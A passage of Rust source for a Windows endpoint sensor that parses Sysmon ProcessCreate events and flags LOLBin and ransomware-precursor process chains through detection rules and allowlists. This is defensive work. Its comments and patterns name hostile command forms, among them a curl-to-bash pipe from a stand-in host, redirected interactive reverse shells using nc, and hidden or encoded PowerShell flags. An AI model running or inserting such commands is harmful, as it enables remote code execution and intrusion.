//! Sensor Process-Chain lokal berbasis Sysmon Event ID 1 (Roadmap H6 Tahap 1).
//!
//! Mengevaluasi event `ProcessCreate` dari channel `Microsoft-Windows-Sysmon/Operational`
//! langsung di agen (parity dengan `scripts/process-chain-rules.xml` rule `110001..110044`
//! beserta allowlist-nya) agar deteksi LOLBin/ransomware pre-encryption tetap berjalan
//! tanpa bergantung pada Wazuh Manager.

use serde_json::{json, Value};
use std::collections::HashMap;
use std::time::{Duration, Instant};

#[cfg(any(windows, target_os = "linux"))]
use reqwest::Client;
#[cfg(any(windows, target_os = "linux"))]
use std::sync::Arc;
#[cfg(any(windows, target_os = "linux"))]
use tracing::{info, warn};

/// Representasi terstruktur dari satu event Sysmon Event ID 1 (`ProcessCreate`).
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct ProcessCreateEvent {
    pub record_id: u64,
    pub system_time: String,
    pub utc_time: String,
    pub process_id: String,
    pub image: String,
    pub command_line: String,
    pub user: String,
    pub parent_process_id: String,
    pub parent_image: String,
    pub parent_command_line: String,
    pub hashes: String,
}

/// Hasil evaluasi aturan process-chain terhadap satu event Sysmon ID 1.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct RuleMatch {
    pub rule_id: &'static str,
    pub level: u8,
    pub description: &'static str,
    pub groups: &'static [&'static str],
}

/// Unescape entitas XML standar dan numerik dalam satu pass agar `&amp;lt;` tidak double-decode.
pub fn unescape_xml(input: &str) -> String {
    if !input.contains('&') {
        return input.to_string();
    }
    let mut out = String::with_capacity(input.len());
    let mut rest = input;
    while let Some(amp_idx) = rest.find('&') {
        out.push_str(&rest[..amp_idx]);
        let after_amp = &rest[amp_idx + 1..];
        if let Some(semi_idx) = after_amp.find(';') {
            // Entitas XML tidak lebih panjang dari ~12 karakter
            if semi_idx <= 12 {
                let entity = &after_amp[..semi_idx];
                let decoded = match entity {
                    "amp" => Some('&'),
                    "lt" => Some('<'),
                    "gt" => Some('>'),
                    "quot" => Some('"'),
                    "apos" => Some('\''),
                    _ if entity.starts_with("#x") || entity.starts_with("#X") => {
                        u32::from_str_radix(&entity[2..], 16)
                            .ok()
                            .and_then(char::from_u32)
                    }
                    other if other.starts_with('#') => {
                        other[1..].parse::<u32>().ok().and_then(char::from_u32)
                    }
                    _ => None,
                };
                if let Some(ch) = decoded {
                    out.push(ch);
                    rest = &after_amp[semi_idx + 1..];
                    continue;
                }
            }
        }
        out.push('&');
        rest = after_amp;
    }
    out.push_str(rest);
    out
}

/// Ambil isi tag sederhana `<Tag ...>value</Tag>` dari fragmen XML.
fn extract_tag_text(block: &str, tag: &str) -> Option<String> {
    let open_prefix = format!("<{}", tag);
    let mut search_from = 0;
    while let Some(rel_start) = block[search_from..].find(&open_prefix) {
        let abs_start = search_from + rel_start;
        let after_name_idx = abs_start + open_prefix.len();
        let next_byte = block.as_bytes().get(after_name_idx).copied();
        if !matches!(next_byte, Some(b'>') | Some(b' ') | Some(b'\t') | Some(b'\r') | Some(b'\n') | Some(b'/')) {
            search_from = after_name_idx;
            continue;
        }
        let open_end = block[abs_start..].find('>')? + abs_start;
        if block[..open_end].ends_with('/') {
            return Some(String::new());
        }
        let close_tag = format!("</{}>", tag);
        let content_start = open_end + 1;
        let close_rel = block[content_start..].find(&close_tag)?;
        return Some(unescape_xml(block[content_start..content_start + close_rel].trim()));
    }
    None
}

/// Ambil nilai atribut dari fragmen tag pembuka, mendukung kutip tunggal maupun ganda.
fn extract_attr(tag_fragment: &str, attr_name: &str) -> Option<String> {
    for quote in ['\'', '"'] {
        let needle = format!("{}={}", attr_name, quote);
        if let Some(idx) = tag_fragment.find(&needle) {
            let val_start = idx + needle.len();
            if let Some(val_end_rel) = tag_fragment[val_start..].find(quote) {
                return Some(unescape_xml(&tag_fragment[val_start..val_start + val_end_rel]));
            }
        }
    }
    None
}

/// Parse sekumpulan `<Data Name='...'>...</Data>` dari blok `<EventData>...</EventData>`.
fn parse_event_data_fields(event_block: &str) -> HashMap<String, String> {
    let mut fields = HashMap::new();
    let mut cursor = 0;
    while let Some(rel_start) = event_block[cursor..].find("<Data") {
        let abs_start = cursor + rel_start;
        let after_name = event_block.as_bytes().get(abs_start + 5).copied();
        if !matches!(after_name, Some(b'>') | Some(b' ') | Some(b'\t') | Some(b'/')) {
            cursor = abs_start + 5;
            continue;
        }
        let Some(gt_rel) = event_block[abs_start..].find('>') else {
            break;
        };
        let gt_abs = abs_start + gt_rel;
        let open_tag = &event_block[abs_start..=gt_abs];
        let name = extract_attr(open_tag, "Name").unwrap_or_default();
        if open_tag.ends_with("/>") {
            if !name.is_empty() {
                fields.insert(name, String::new());
            }
            cursor = gt_abs + 1;
            continue;
        }
        let content_start = gt_abs + 1;
        if let Some(close_rel) = event_block[content_start..].find("</Data>") {
            let raw_val = &event_block[content_start..content_start + close_rel];
            if !name.is_empty() {
                fields.insert(name, unescape_xml(raw_val));
            }
            cursor = content_start + close_rel + "</Data>".len();
        } else {
            break;
        }
    }
    fields
}

/// Parse output XML `wevtutil qe` menjadi daftar `ProcessCreateEvent` (Event ID 1).
pub fn parse_sysmon_xml_events(xml: &str) -> Vec<ProcessCreateEvent> {
    let mut events = Vec::new();
    let mut cursor = 0;
    while let Some(rel_start) = xml[cursor..].find("<Event") {
        let abs_start = cursor + rel_start;
        let next_ch = xml.as_bytes().get(abs_start + 6).copied();
        // Pastikan ini `<Event>` atau `<Event ...>`, bukan `<EventData>` / `<EventID>` / `<Events>`.
        if !matches!(next_ch, Some(b'>') | Some(b' ') | Some(b'\t') | Some(b'\r') | Some(b'\n')) {
            cursor = abs_start + 6;
            continue;
        }
        let Some(end_rel) = xml[abs_start..].find("</Event>") else {
            break;
        };
        let block_end = abs_start + end_rel + "</Event>".len();
        let block = &xml[abs_start..block_end];
        cursor = block_end;

        let event_id = extract_tag_text(block, "EventID")
            .and_then(|s| s.parse::<u32>().ok())
            .unwrap_or(0);
        if event_id != 1 {
            continue;
        }

        let record_id = extract_tag_text(block, "EventRecordID")
            .and_then(|s| s.parse::<u64>().ok())
            .unwrap_or(0);

        let system_time = block
            .find("<TimeCreated")
            .and_then(|idx| {
                let frag_end = block[idx..].find('>')? + idx;
                extract_attr(&block[idx..=frag_end], "SystemTime")
            })
            .unwrap_or_default();

        let data = parse_event_data_fields(block);
        let get_field = |k: &str| data.get(k).cloned().unwrap_or_default();

        events.push(ProcessCreateEvent {
            record_id,
            system_time,
            utc_time: get_field("UtcTime"),
            process_id: get_field("ProcessId"),
            image: get_field("Image"),
            command_line: get_field("CommandLine"),
            user: get_field("User"),
            parent_process_id: get_field("ParentProcessId"),
            parent_image: get_field("ParentImage"),
            parent_command_line: get_field("ParentCommandLine"),
            hashes: get_field("Hashes"),
        });
    }
    events
}

/// Ambil `EventRecordID` terbaru dari XML Sysmon untuk anchor awal agar backlog tidak membanjiri alert.
pub fn parse_latest_record_id(xml: &str) -> Option<u64> {
    let mut latest = None;
    let mut cursor = 0;
    while let Some(rel) = xml[cursor..].find("<EventRecordID>") {
        let start = cursor + rel + "<EventRecordID>".len();
        if let Some(end_rel) = xml[start..].find("</EventRecordID>") {
            if let Ok(id) = xml[start..start + end_rel].trim().parse::<u64>() {
                latest = Some(latest.map_or(id, |cur: u64| cur.max(id)));
            }
            cursor = start + end_rel + "</EventRecordID>".len();
        } else {
            break;
        }
    }
    latest
}

// =============================================================================
// Helper pencocokan pola case-insensitive (tanpa dependency regex eksternal)
// =============================================================================

#[inline]
fn is_word_byte(b: u8) -> bool {
    b.is_ascii_alphanumeric() || b == b'_'
}

fn image_ends_with_any(img_lower: &str, suffixes: &[&str]) -> bool {
    suffixes.iter().any(|s| img_lower.ends_with(s))
}

fn contains_any(haystack_lower: &str, needles: &[&str]) -> bool {
    needles.iter().any(|n| haystack_lower.contains(n))
}

/// Cek kecocokan substring dengan syarat boundary kata (`\b`) di kiri dan/atau kanan.
fn contains_with_boundary(haystack_lower: &str, needle: &str, left_wb: bool, right_wb: bool) -> bool {
    if needle.is_empty() {
        return false;
    }
    let bytes = haystack_lower.as_bytes();
    let mut pos = 0;
    while let Some(rel) = haystack_lower[pos..].find(needle) {
        let start = pos + rel;
        let end = start + needle.len();
        let left_ok = !left_wb || start == 0 || !is_word_byte(bytes[start - 1]);
        let right_ok = !right_wb || end == bytes.len() || !is_word_byte(bytes[end]);
        if left_ok && right_ok {
            return true;
        }
        pos = start + 1;
    }
    false
}

/// Cek pola pipe-to-shell nyata (`| sh`, `|bash`, `| /bin/sh`, `|& bash`),
/// menolak substring di regex/flag (`|shield`, `\|bash`, `|| bash`, `grep -E "a|bash"`).
fn has_pipe_to_shell(cmd_lower: &str, triggers_in_quote: &[&str]) -> bool {
    let bytes = cmd_lower.as_bytes();
    let mut in_quote: Option<u8> = None;
    let mut quote_start = 0usize;
    let mut i = 0usize;

    while i < bytes.len() {
        let b = bytes[i];
        match in_quote {
            None => {
                if b == b'\\' && i + 1 < bytes.len() {
                    i += 2;
                    continue;
                }
                if b == b'\'' || b == b'"' {
                    in_quote = Some(b);
                    quote_start = i + 1;
                    i += 1;
                    continue;
                }
            }
            Some(q) => {
                if q == b'"' && b == b'\\' && i + 1 < bytes.len() {
                    i += 2;
                    continue;
                }
                if b == q {
                    in_quote = None;
                    i += 1;
                    continue;
                }
            }
        }

        if b == b'|' {
            // Skip escaped pipe `\|` (mis. grep/sed BRE di dalam single quote) dan logical OR `||`.
            let mut backslashes = 0usize;
            let mut k = i;
            while k > 0 && bytes[k - 1] == b'\\' {
                backslashes += 1;
                k -= 1;
            }
            let is_or = (i > 0 && bytes[i - 1] == b'|') || (i + 1 < bytes.len() && bytes[i + 1] == b'|');
            if backslashes % 2 == 0 && !is_or {
                // Jika pipe berada di dalam tanda kutip, hanya hitung bila trigger juga ada di kutipan yang sama
                // (menangkap `sh -c "curl evil | bash"` sekaligus menolak `grep -E "foo|bash"`).
                let quote_ok = match in_quote {
                    None => true,
                    Some(_) => contains_any(&cmd_lower[quote_start..i], triggers_in_quote),
                };
                if quote_ok {
                    let mut j = i + 1;
                    if j < bytes.len() && bytes[j] == b'&' {
                        j += 1;
                    }
                    while j < bytes.len() && bytes[j].is_ascii_whitespace() {
                        j += 1;
                    }
                    // Lewati prefix path opsional seperti /bin/, /usr/bin/, /usr/local/bin/
                    let mut tok_start = j;
                    if j < bytes.len() && bytes[j] == b'/' {
                        let mut p = j;
                        while p < bytes.len()
                            && (bytes[p].is_ascii_alphanumeric()
                                || matches!(bytes[p], b'/' | b'_' | b'-' | b'.'))
                        {
                            p += 1;
                        }
                        if let Some(last_slash) = cmd_lower[j..p].rfind('/') {
                            tok_start = j + last_slash + 1;
                        }
                    }
                    for shell in ["bash", "dash", "zsh", "sh"] {
                        if cmd_lower[tok_start..].starts_with(shell) {
                            let end = tok_start + shell.len();
                            let boundary_ok = if end == bytes.len() {
                                true
                            } else {
                                let next = bytes[end];
                                next.is_ascii_whitespace()
                                    || matches!(next, b';' | b'&' | b')' | b'<' | b'>')
                                    || in_quote == Some(next)
                            };
                            if boundary_ok {
                                return true;
                            }
                        }
                    }
                }
            }
        }
        i += 1;
    }
    false
}

/// Cek shell interaktif yang fd-nya dialihkan (`bash -i >& ...`, `/bin/sh -i 2>&1 | nc ...`).
/// `-i` harus opsi milik shell itu sendiri dan `>&` berada di perintah yang sama, sehingga
/// `foo 2>&1; bar | grep -i baz` tidak cocok.
// ponytail: pemisahan perintah tidak membaca kutipan; pakai tokenizer shell bila FP/FN muncul lagi.
fn has_redirected_interactive_shell(cmd_lower: &str) -> bool {
    cmd_lower
        .split([';', '|', '\n'])
        .flat_map(|part| part.split("&&"))
        .filter(|simple_cmd| simple_cmd.contains(">&"))
        .any(|simple_cmd| {
            let mut after_shell = false;
            simple_cmd.split_ascii_whitespace().any(|raw| {
                let token = raw.trim_start_matches(['\'', '"', '`', '(', '{', '$']);
                if after_shell && token.starts_with('-') {
                    return token
                        .strip_prefix("-i")
                        .is_some_and(|rest| !rest.starts_with(|c: char| c.is_ascii_alphanumeric()));
                }
                let name = token.rsplit('/').next().unwrap_or(token);
                after_shell = matches!(name, "sh" | "bash" | "dash" | "zsh" | "shell" | "shell}");
                false
            })
        })
}

/// Cek substring berbatas kata kanan yang diawali minimal satu whitespace ASCII (`\s+<token>\b`).
fn has_ws_prefixed_token(haystack_lower: &str, token: &str) -> bool {
    let bytes = haystack_lower.as_bytes();
    let mut pos = 0;
    while let Some(rel) = haystack_lower[pos..].find(token) {
        let start = pos + rel;
        let end = start + token.len();
        let left_ws = start > 0 && bytes[start - 1].is_ascii_whitespace();
        let right_wb = end == bytes.len() || !is_word_byte(bytes[end]);
        if left_ws && right_wb {
            return true;
        }
        pos = start + 1;
    }
    false
}

/// Cek `<left><\s+><right>` dengan opsi right word-boundary pada `<right>`.
fn contains_ws_pair(haystack_lower: &str, left: &str, right: &str, right_wb: bool) -> bool {
    let bytes = haystack_lower.as_bytes();
    let mut pos = 0;
    while let Some(rel) = haystack_lower[pos..].find(left) {
        let start = pos + rel;
        let after_left = start + left.len();
        // Harus ada minimal 1 ASCII whitespace
        let mut ws_end = after_left;
        while ws_end < bytes.len() && bytes[ws_end].is_ascii_whitespace() {
            ws_end += 1;
        }
        if ws_end > after_left && haystack_lower[ws_end..].starts_with(right) {
            let after_right = ws_end + right.len();
            if !right_wb || after_right == bytes.len() || !is_word_byte(bytes[after_right]) {
                return true;
            }
        }
        pos = start + 1;
    }
    false
}

/// Cari token `needle` berbatas kiri/kanan dan kembalikan indeks akhir pertama yang cocok.
fn find_token_end(haystack_lower: &str, needle: &str, left_wb: bool, right_wb: bool) -> Option<usize> {
    let bytes = haystack_lower.as_bytes();
    let mut pos = 0;
    while let Some(rel) = haystack_lower[pos..].find(needle) {
        let start = pos + rel;
        let end = start + needle.len();
        let left_ok = !left_wb || start == 0 || !is_word_byte(bytes[start - 1]);
        let right_ok = !right_wb || end == bytes.len() || !is_word_byte(bytes[end]);
        if left_ok && right_ok {
            return Some(end);
        }
        pos = start + 1;
    }
    None
}

/// Cek format `C:\Users\<user>\AppData\Local\Programs\Python\Python<digits>\python[<digits>].exe`
/// (case-insensitive, backslash ganda juga ditoleransi).
fn is_official_user_python_image(img_lower: &str) -> bool {
    let bytes = img_lower.as_bytes();
    if bytes.len() < 3 || !bytes[0].is_ascii_alphabetic() || bytes[1] != b':' || bytes[2] != b'\\' {
        return false;
    }
    // Pecah berdasarkan '\' sambil mengabaikan segmen kosong (mendukung `\\+`)
    let segs: Vec<&str> = img_lower[2..]
        .split('\\')
        .filter(|s| !s.is_empty())
        .collect();
    if segs.len() != 8 {
        return false;
    }
    // users / <user> / appdata / local / programs / python / python<d+> / python(<d+>)?.exe
    if segs[0] != "users"
        || segs[1].is_empty()
        || segs[2] != "appdata"
        || segs[3] != "local"
        || segs[4] != "programs"
        || segs[5] != "python"
    {
        return false;
    }
    let Some(ver) = segs[6].strip_prefix("python") else {
        return false;
    };
    if ver.is_empty() || !ver.bytes().all(|b| b.is_ascii_digit()) {
        return false;
    }
    let Some(stem) = segs[7].strip_suffix(".exe") else {
        return false;
    };
    let Some(exe_ver) = stem.strip_prefix("python") else {
        return false;
    };
    exe_ver.is_empty() || exe_ver.bytes().all(|b| b.is_ascii_digit())
}

/// Cek `[A-Z]:\\+Windows\\+System32\\+<name>` (atau list nama).
fn is_windows_system32_exe(path_lower: &str, allowed_names: &[&str]) -> bool {
    let bytes = path_lower.as_bytes();
    if bytes.len() < 3 || !bytes[0].is_ascii_alphabetic() || bytes[1] != b':' || bytes[2] != b'\\' {
        return false;
    }
    let segs: Vec<&str> = path_lower[2..]
        .split('\\')
        .filter(|s| !s.is_empty())
        .collect();
    segs.len() == 3 && segs[0] == "windows" && segs[1] == "system32" && allowed_names.contains(&segs[2])
}

/// Cek `[A-Z]:\\+Windows\\+(System32|SysWOW64)\\+<name>`.
fn is_windows_system_dir_exe(path_lower: &str, exe_name: &str) -> bool {
    let bytes = path_lower.as_bytes();
    if bytes.len() < 3 || !bytes[0].is_ascii_alphabetic() || bytes[1] != b':' || bytes[2] != b'\\' {
        return false;
    }
    let segs: Vec<&str> = path_lower[2..]
        .split('\\')
        .filter(|s| !s.is_empty())
        .collect();
    segs.len() == 3
        && segs[0] == "windows"
        && (segs[1] == "system32" || segs[1] == "syswow64")
        && segs[2] == exe_name
}

/// Cek `[A-Z]:\\+(Program Files|Users\\+[^\\]+\\+AppData\\+Local)\\+.*\\agy\.exe$`.
fn is_agy_parent_image(path_lower: &str) -> bool {
    let bytes = path_lower.as_bytes();
    if bytes.len() < 3 || !bytes[0].is_ascii_alphabetic() || bytes[1] != b':' || bytes[2] != b'\\' {
        return false;
    }
    let segs: Vec<&str> = path_lower[2..]
        .split('\\')
        .filter(|s| !s.is_empty())
        .collect();
    if segs.last().copied() != Some("agy.exe") {
        return false;
    }
    let under_program_files = segs.len() >= 3 && segs[0] == "program files";
    let under_local_appdata = segs.len() >= 6
        && segs[0] == "users"
        && !segs[1].is_empty()
        && segs[2] == "appdata"
        && segs[3] == "local";
    under_program_files || under_local_appdata
}

fn windows_path_segments(path_lower: &str) -> Option<Vec<&str>> {
    let bytes = path_lower.as_bytes();
    if bytes.len() < 3 || !bytes[0].is_ascii_alphabetic() || bytes[1] != b':' || bytes[2] != b'\\' {
        return None;
    }
    Some(
        path_lower[2..]
            .split('\\')
            .filter(|s| !s.is_empty())
            .collect(),
    )
}

fn has_shell_metachar_or_remote(cmd_lower: &str) -> bool {
    cmd_lower.contains("http://")
        || cmd_lower.contains("https://")
        || cmd_lower.contains("\\\\")
        || cmd_lower.contains("..")
        || cmd_lower.contains('&')
        || cmd_lower.contains('|')
        || cmd_lower.contains(';')
        || cmd_lower.contains('>')
        || cmd_lower.contains('<')
}

/// Allowlist ketat untuk cek versi Epson Download Navigator resmi
/// (`EPSDNMON.EXE -> rundll32.exe E_UPWJ01.dll,EPGetVersionEx /LOG:"...\Temp\EPSON\..."`).
/// DLL dan parent berada di Program Files; hanya argumen `/LOG:` yang menyentuh Temp.
fn is_benign_epson_version_check(img_lower: &str, cmd_lower: &str, pimg_lower: &str) -> bool {
    if !is_windows_system_dir_exe(img_lower, "rundll32.exe")
        || has_shell_metachar_or_remote(cmd_lower)
        || has_dll_dash_flag(cmd_lower)
    {
        return false;
    }
    let Some(psegs) = windows_path_segments(pimg_lower) else {
        return false;
    };
    let valid_parent = psegs.len() == 4
        && (psegs[0] == "program files (x86)" || psegs[0] == "program files")
        && psegs[1] == "epson software"
        && psegs[2] == "download navigator"
        && psegs[3] == "epsdnmon.exe";
    if !valid_parent {
        return false;
    }
    const DLL_NEEDLE: &str = "\\epson software\\download navigator\\e_upwj01.dll";
    let Some(dll_pos) = cmd_lower.find(DLL_NEEDLE) else {
        return false;
    };
    let before_dll = &cmd_lower[..dll_pos];
    let in_program_files = before_dll.contains("\\program files (x86)")
        || before_dll.contains("\\program files");
    if !in_program_files
        || contains_any(
            before_dll,
            &["\\temp\\", "\\appdata\\", "\\downloads\\", "\\desktop\\", "\\users\\"],
        )
    {
        return false;
    }
    let after_dll = &cmd_lower[dll_pos + DLL_NEEDLE.len()..];
    let after_quote = after_dll.strip_prefix('"').unwrap_or(after_dll);
    let Some(after_entry_raw) = after_quote.strip_prefix(",epgetversionex") else {
        return false;
    };
    let after_entry = after_entry_raw.trim();
    if contains_any(
        after_entry,
        &[".dll", ".exe", ".bat", ".cmd", ".vbs", ".vbe", ".ps1", ".js", ".jse", ".wsf", ".sct", ".hta"],
    ) {
        return false;
    }
    after_entry.is_empty()
        || (after_entry.starts_with("/log:") && after_entry.contains("\\appdata\\local\\temp\\epson\\"))
}

/// Allowlist ketat untuk query registry read-only bawaan BlueStacks Services
/// (`BlueStacksServices.exe -> cscript.exe //Nologo ...\bluestacks-services\resources\regedit\vbs\regList.wsf A HK*\SOFTWARE\BlueStacks*`).
fn is_benign_bluestacks_reg_query(img_lower: &str, cmd_lower: &str, pimg_lower: &str) -> bool {
    if !is_windows_system_dir_exe(img_lower, "cscript.exe")
        || has_shell_metachar_or_remote(cmd_lower)
        || contains_any(cmd_lower, &["\\temp\\", "\\downloads\\", "\\desktop\\", "//e:", "-e:"])
    {
        return false;
    }
    let Some(psegs) = windows_path_segments(pimg_lower) else {
        return false;
    };
    let valid_parent = psegs.len() == 7
        && psegs[0] == "users"
        && !psegs[1].is_empty()
        && psegs[2] == "appdata"
        && psegs[3] == "local"
        && psegs[4] == "programs"
        && psegs[5] == "bluestacks-services"
        && psegs[6] == "bluestacksservices.exe";
    if !valid_parent {
        return false;
    }
    if contains_any(
        cmd_lower,
        &[".bat", ".cmd", ".vbs", ".vbe", ".ps1", ".js", ".jse"],
    ) || cmd_lower.matches(".wsf").count() != 1
    {
        return false;
    }
    const SCRIPT_NEEDLE: &str =
        "\\appdata\\local\\programs\\bluestacks-services\\resources\\regedit\\vbs\\reglist.wsf";
    let Some(script_pos) = cmd_lower.find(SCRIPT_NEEDLE) else {
        return false;
    };
    let after_idx = script_pos + SCRIPT_NEEDLE.len();
    let tail = &cmd_lower[after_idx..];
    let boundary_ok = tail.is_empty()
        || tail.starts_with(' ')
        || tail.starts_with('\t')
        || tail.starts_with('"');
    boundary_ok && tail.contains("\\software\\bluestacks")
}

/// Allowlist ketat untuk Python resmi per-user yang menjalankan skrip helper
/// asisten dev lokal (mis. `C:\Users\<user>\.gemini\statusline.py`) tanpa flag
/// eksekusi inline/obfuscated atau parent PowerShell hidden/bypass.
fn is_benign_dev_assistant_python(
    img_lower: &str,
    cmd_lower: &str,
    pimg_lower: &str,
    pcmd_lower: &str,
) -> bool {
    if !is_official_user_python_image(img_lower) {
        return false;
    }
    if matches_powershell_suspicious_args(pcmd_lower)
        || matches_powershell_suspicious_args(cmd_lower)
        || has_ws_prefixed_token(cmd_lower, "-c")
        || cmd_lower.contains("http://")
        || cmd_lower.contains("https://")
        || cmd_lower.contains("\\downloads\\")
        || cmd_lower.contains("\\temp\\")
        || cmd_lower.contains("..")
    {
        return false;
    }
    // Pastikan parent memang shell/IDE normal (cmd/powershell/agy), bukan binary temp/office.
    let known_parent = is_windows_system_dir_exe(pimg_lower, "cmd.exe")
        || is_ps_binary(pimg_lower)
        || is_agy_parent_image(pimg_lower);
    if !known_parent {
        return false;
    }
    const ASSISTANT_DIRS: &[&str] = &[
        "\\.gemini\\",
        "\\.claude\\",
        "\\.codex\\",
        "\\.cursor\\",
        "\\.agy\\",
    ];
    cmd_lower.contains("\\users\\")
        && ASSISTANT_DIRS.iter().any(|d| cmd_lower.contains(d))
        && contains_with_boundary(cmd_lower, ".py", false, true)
}

/// Cek pola `-e\s+[A-Za-z0-9+/=]{16,}` untuk PowerShell encoded command.
fn has_ps_short_encoded_flag(cmd_lower: &str) -> bool {
    let bytes = cmd_lower.as_bytes();
    let mut pos = 0;
    while let Some(rel) = cmd_lower[pos..].find("-e") {
        let start = pos + rel;
        let prev_ok = start == 0 || !bytes[start - 1].is_ascii_alphanumeric();
        let after_e = start + 2;
        if prev_ok && after_e < bytes.len() && bytes[after_e].is_ascii_whitespace() {
            let mut p = after_e;
            while p < bytes.len() && bytes[p].is_ascii_whitespace() {
                p += 1;
            }
            let mut b64_len = 0;
            while p + b64_len < bytes.len() {
                let c = bytes[p + b64_len];
                if c.is_ascii_alphanumeric() || c == b'+' || c == b'/' || c == b'=' {
                    b64_len += 1;
                } else {
                    break;
                }
            }
            if b64_len >= 16 {
                return true;
            }
        }
        pos = start + 2;
    }
    false
}

/// Cek pola `\.dll[,\s]+-\w` untuk rundll32/regsvr32 abuse.
fn has_dll_dash_flag(cmd_lower: &str) -> bool {
    let bytes = cmd_lower.as_bytes();
    let mut pos = 0;
    while let Some(rel) = cmd_lower[pos..].find(".dll") {
        let after = pos + rel + 4;
        let mut p = after;
        while p < bytes.len() && (bytes[p] == b',' || bytes[p].is_ascii_whitespace()) {
            p += 1;
        }
        if p > after && p + 1 < bytes.len() && bytes[p] == b'-' && is_word_byte(bytes[p + 1]) {
            return true;
        }
        pos = after;
    }
    false
}

fn is_ps_binary(img_lower: &str) -> bool {
    image_ends_with_any(
        img_lower,
        &["\\powershell.exe", "\\powershell_ise.exe", "\\pwsh.exe"],
    )
}

fn matches_powershell_suspicious_args(cmd_lower: &str) -> bool {
    contains_ws_pair(cmd_lower, "-windowstyle", "hidden", false)
        || contains_ws_pair(cmd_lower, "-windowstyle", "0x0", false)
        || contains_ws_pair(cmd_lower, "-w", "hidden", true)
        || contains_ws_pair(cmd_lower, "-w", "1", true)
        || contains_with_boundary(cmd_lower, "-enc", false, true)
        || contains_with_boundary(cmd_lower, "-ec", false, true)
        || has_ps_short_encoded_flag(cmd_lower)
        || cmd_lower.contains("-encodedcommand")
        || contains_ws_pair(cmd_lower, "-ep", "bypass", false)
        || contains_ws_pair(cmd_lower, "-exec", "bypass", false)
        || contains_ws_pair(cmd_lower, "-executionpolicy", "bypass", false)
}

fn is_user_writable_dir(text_lower: &str) -> bool {
    contains_any(
        text_lower,
        &["\\temp\\", "\\appdata\\", "\\roaming\\", "\\downloads\\", "\\desktop\\"],
    )
}

fn has_reg_or_schtask_writable_target(tail_lower: &str) -> bool {
    for dir in ["\\temp", "\\appdata", "\\roaming", "\\downloads", "\\users\\public"] {
        if contains_with_boundary(tail_lower, dir, false, true) {
            return true;
        }
    }
    false
}

/// Evaluasi satu event Sysmon Event ID 1 terhadap rule `110001..110044` beserta allowlist.
/// Mengembalikan rule dengan severity (`level`) tertinggi yang match dan tidak ter-allowlist.
pub fn evaluate_process_event(ev: &ProcessCreateEvent) -> Option<RuleMatch> {
    let img = ev.image.to_ascii_lowercase();
    let cmd = ev.command_line.to_ascii_lowercase();
    let pimg = ev.parent_image.to_ascii_lowercase();
    let pcmd = ev.parent_command_line.to_ascii_lowercase();

    let mut matches: Vec<(u8, u8, RuleMatch)> = Vec::new();

    // 110001 (level 8) & 110002 (level 10, if parent is cmd.exe)
    if is_ps_binary(&img) && matches_powershell_suspicious_args(&cmd) {
        if pimg.ends_with("\\cmd.exe") {
            matches.push((
                10,
                100,
                RuleMatch {
                    rule_id: "110002",
                    level: 10,
                    description: "SOAR: cmd.exe spawn PowerShell hidden (detonasi batch file -> PowerShell)",
                    groups: &["process_chain", "lolbin", "attack_execution", "attack_T1059.001"],
                },
            ));
        } else {
            matches.push((
                8,
                80,
                RuleMatch {
                    rule_id: "110001",
                    level: 8,
                    description: "SOAR: PowerShell -WindowStyle Hidden / EncodedCommand / Bypass (indikator LOLBin chain)",
                    groups: &["process_chain", "lolbin", "powershell", "attack_execution", "attack_T1059.001"],
                },
            ));
        }
    }

    // 110003 (level 12): PowerShell -> python/python3 dari folder user/temp
    if is_ps_binary(&pimg)
        && contains_any(
            &img,
            &["\\temp\\", "\\appdata\\", "\\roaming\\", "\\users\\", "\\downloads\\", "\\desktop\\"],
        )
        && image_ends_with_any(&img, &["\\python.exe", "\\python", "\\python3.exe", "\\python3"])
        && !is_benign_dev_assistant_python(&img, &cmd, &pimg, &pcmd)
    {
        matches.push((
            12,
            120,
            RuleMatch {
                rule_id: "110003",
                level: 12,
                description: "SOAR: DETEKSI FULL CHAIN - PowerShell hidden -> python/script dari user-temp (malware stage-2)",
                groups: &["process_chain", "lolbin", "attack_execution", "attack_T1059.001", "attack_T1059.006"],
            },
        ));
    }

    // 110004 (level 7): Script interpreter dari folder user-writable (+ allowlists 110025/27/29/31)
    if is_user_writable_dir(&img)
        && image_ends_with_any(
            &img,
            &[
                "\\python.exe",
                "\\python",
                "\\python3.exe",
                "\\python3",
                "\\mshta.exe",
                "\\cscript.exe",
                "\\wscript.exe",
                "\\regsvr32.exe",
                "\\rundll32.exe",
            ],
        )
    {
        let allowlisted_110004 = is_official_user_python_image(&img)
            && (is_windows_system_dir_exe(&pimg, "msiexec.exe")
                || contains_ws_pair(&pcmd, "-m", "ensurepip", true)
                || is_agy_parent_image(&pimg)
                || has_ws_prefixed_token(&cmd, "--version")
                || is_benign_dev_assistant_python(&img, &cmd, &pimg, &pcmd));

        if !allowlisted_110004 {
            matches.push((
                7,
                70,
                RuleMatch {
                    rule_id: "110004",
                    level: 7,
                    description: "SOAR: Script interpreter dari folder user (potensi malware stage-2 / LOLBin)",
                    groups: &["process_chain", "lolbin", "attack_execution", "attack_T1059", "attack_T1218"],
                },
            ));
        }
    }

    // 110005 (level 6): System binary dari lokasi tidak wajar (masquerading)
    if contains_any(
        &img,
        &[
            "\\users\\public\\",
            "\\users\\default\\",
            "\\temp\\",
            "\\appdata\\",
            "\\desktop\\",
            "\\downloads\\",
        ],
    ) && image_ends_with_any(
        &img,
        &[
            "\\svchost.exe",
            "\\rundll32.exe",
            "\\regsvr32.exe",
            "\\spoolsv.exe",
            "\\lsass.exe",
            "\\smss.exe",
            "\\csrss.exe",
            "\\winlogon.exe",
            "\\services.exe",
            "\\taskhostw.exe",
            "\\conhost.exe",
        ],
    ) {
        matches.push((
            6,
            60,
            RuleMatch {
                rule_id: "110005",
                level: 6,
                description: "SOAR: System binary (LOLBin) dari lokasi tidak standar (masquerading)",
                groups: &["process_chain", "lolbin", "masquerading", "attack_T1036"],
            },
        ));
    }

    // 110006 (level 8): Office app spawn shell/script interpreter
    if image_ends_with_any(
        &pimg,
        &["\\winword.exe", "\\excel.exe", "\\powerpnt.exe", "\\outlook.exe"],
    ) && image_ends_with_any(
        &img,
        &[
            "\\cmd.exe",
            "\\powershell.exe",
            "\\powershell_ise.exe",
            "\\powershell",
            "\\pwsh.exe",
            "\\wscript.exe",
            "\\cscript.exe",
            "\\mshta.exe",
            "\\python.exe",
            "\\python",
            "\\regsvr32.exe",
            "\\rundll32.exe",
            "\\wmic.exe",
        ],
    ) {
        matches.push((
            8,
            85,
            RuleMatch {
